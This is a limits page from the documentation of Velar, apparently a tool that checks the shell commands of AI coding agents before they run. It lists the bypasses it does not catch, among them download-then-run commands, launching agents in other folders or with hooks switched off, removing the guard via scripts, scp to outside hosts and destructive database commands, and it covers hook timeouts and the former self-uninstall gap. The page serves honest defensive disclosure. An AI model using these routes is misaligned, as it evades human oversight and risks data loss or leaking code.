# What Velar does not do

[日本語](./limits.ja.md) · [Back to the README](../README.md)

- **It is not a sandbox.** Velar reads the text of a command before it runs. It does not see what a program does afterwards.
- **It does not open script files.** `bash ./cleanup.sh` and `npm run clean` are not looked into.
- **It does not remember earlier commands.** A script that was downloaded in one call and started in the next goes through.
- **It cannot help if the agent does not call it,** for example when hooks are switched off in the agent's settings. Since 0.7.0 Velar stops the ways we measured in which an AI can start another agent without its hooks. An agent that is started in another folder or on another machine is not seen if Velar is not set up there.
- **Up to 0.6.0 an AI could remove Velar by itself:** `velar uninstall` went through when the agent ran it. It is stopped since 0.7.0. Removing Velar is done by a person, in a terminal.
- **It hides keys and passwords only in the output of shell commands** (0.7.0), and only those it recognises: by their form, by a name next to them, or in a place such as a Kubernetes Secret. A value that nothing names stays (`kubectl get secret -o jsonpath=…`, `terraform output -raw x`). In Claude Code the output of a command that failed cannot be changed. Files read with other tools, the screen and the agent's own logs keep the original. [Details](../packages/cli/README.md#keys-and-passwords-in-the-output-of-a-command-070)
- **Its records can be made anew by the owner of the computer.** `velar report` notices when single lines were changed, not when everything was written again.
- **It makes mistakes in both directions.** How often it stopped ordinary work is in [what was measured](./measured.md).

Use it together with your agent's own permissions and a sandbox. [How to combine them in Claude Code](../packages/cli/README.md#use-it-together-with-claude-codes-own-permissions-recommended)

## Forms we know we do not catch

They are listed as `KNOWN_LIMITS` in [`guardfall-corpus.ts`](../packages/rules/src/guardfall-corpus.ts), each with a command and the reason (in Japanese). A test checks that the list is true. Some of them:

| Command | Why it goes through |
|---|---|
| `curl -o i.sh https://example.com/i.sh && bash i.sh` | What was downloaded is not on the line |
| `git apply ci.patch` | A patch can write a CI file whose name is not on the line |
| `node run.js "terraform destroy"`, inside a script | If `run.js` runs what it is given, and was written in an earlier call, Velar does not know |
| `dropdb shop_test` | Which server it goes to can be set earlier (`PGHOST`). The name says test, so it is taken for one of your own |
| `docker compose up -d` | The folders a container gets are in the compose file |
| `git checkout -- .` | It throws away edits, but is used every day to undo one's own |
| `cd /tmp/other && claude -p "fix it"` | An agent in another folder does not have the hook of this project. This is ordinary use |
| `claude $OPTS -p "fix it"` | Whether the option switches hooks off is not on the line |
| `npm run remove-it` | A removal that was written into a script earlier is not on the line. Since 0.7.0 `velar uninstall` itself refuses there; one that calls an older version does not |
| `scp -r src u@host.example:/tmp/` | Single source folders and files are not stopped, only whole or packed repositories |

If you find another one, please [tell us](https://github.com/AINEWS05/Velar/issues/new/choose), or use the [private form](../SECURITY.md) if it could help an attacker.

## Agents

| Agent | State | What we know |
|---|---|---|
| Claude Code | Supported | A stopped operation does not run. On Windows without Git for Windows, this needs Claude Code 2.1.309 or later; `init` warns if yours is older |
| Codex CLI | Supported | Measured with Codex 0.180.0 on Linux (WSL2), 2026-12-27: Bash commands, file writes and MCP calls are blocked, also when the hook fails or is too slow. **On Windows, Velar 0.7.1 or later is needed:** the hook of 0.7.0 and older never started there, so Codex 0.180.0 blocked everything and 0.144.6 checked nothing. With 0.7.1, shell commands were stopped in `codex exec` (0.180.0, 0.173.0 and 0.144.6, Windows 11, 2026-12-29); file writes, MCP calls and the usual screen are not measured there. Other versions and systems are not measured. **Until you trust the folder and the hooks, Codex runs everything unchecked;** `codex exec` does not ask. What the AI types into a shell that is already running does not reach the hook, says its documentation. [Details](../packages/cli/README.md#codex-cli-support) |
| GitHub Copilot CLI | Supported | Measured with 1.0.129 on Linux (WSL2), 2026-12-27: reading and writing files, shell commands and MCP calls are blocked, and the agent is told why. **When a hook does not answer in time (60 seconds; 30 when Copilot CLI uses the hook of Claude Code), Copilot CLI runs the operation.** Velar cannot change that, so from 0.7.0 it answers no by itself after 8 seconds. What is left: a computer so busy or asleep that Velar cannot even start in that time. Until you trust the folder, everything runs unchecked. Other versions and systems are not measured. [Details](../packages/cli/README.md#github-copilot-cli-and-grok-build-support) |
| Grok Build, in the terminal | Supported | Measured with 2.0.25 and 1.0.116 on Linux (WSL2), 2026-12-27: the same operations are blocked, also those of a script that the agent runs, and also when the hook fails or is too slow. The agent is told why, but not when a script writes a file; 1.0.116 cuts a long reason. Until you trust the folder, everything runs unchecked. Other versions and systems are not measured. [Details](../packages/cli/README.md#github-copilot-cli-and-grok-build-support) |
| Grok Build Agents Window (formerly Cursor) | Planned | [Renamed](https://grok.com/news/cursor-is-now-grok-build) on 2026-11-30. The code has an adapter (`init --target cursor`) that was tried in part with Cursor on Windows on 2026-11-29. It is not measured since then |
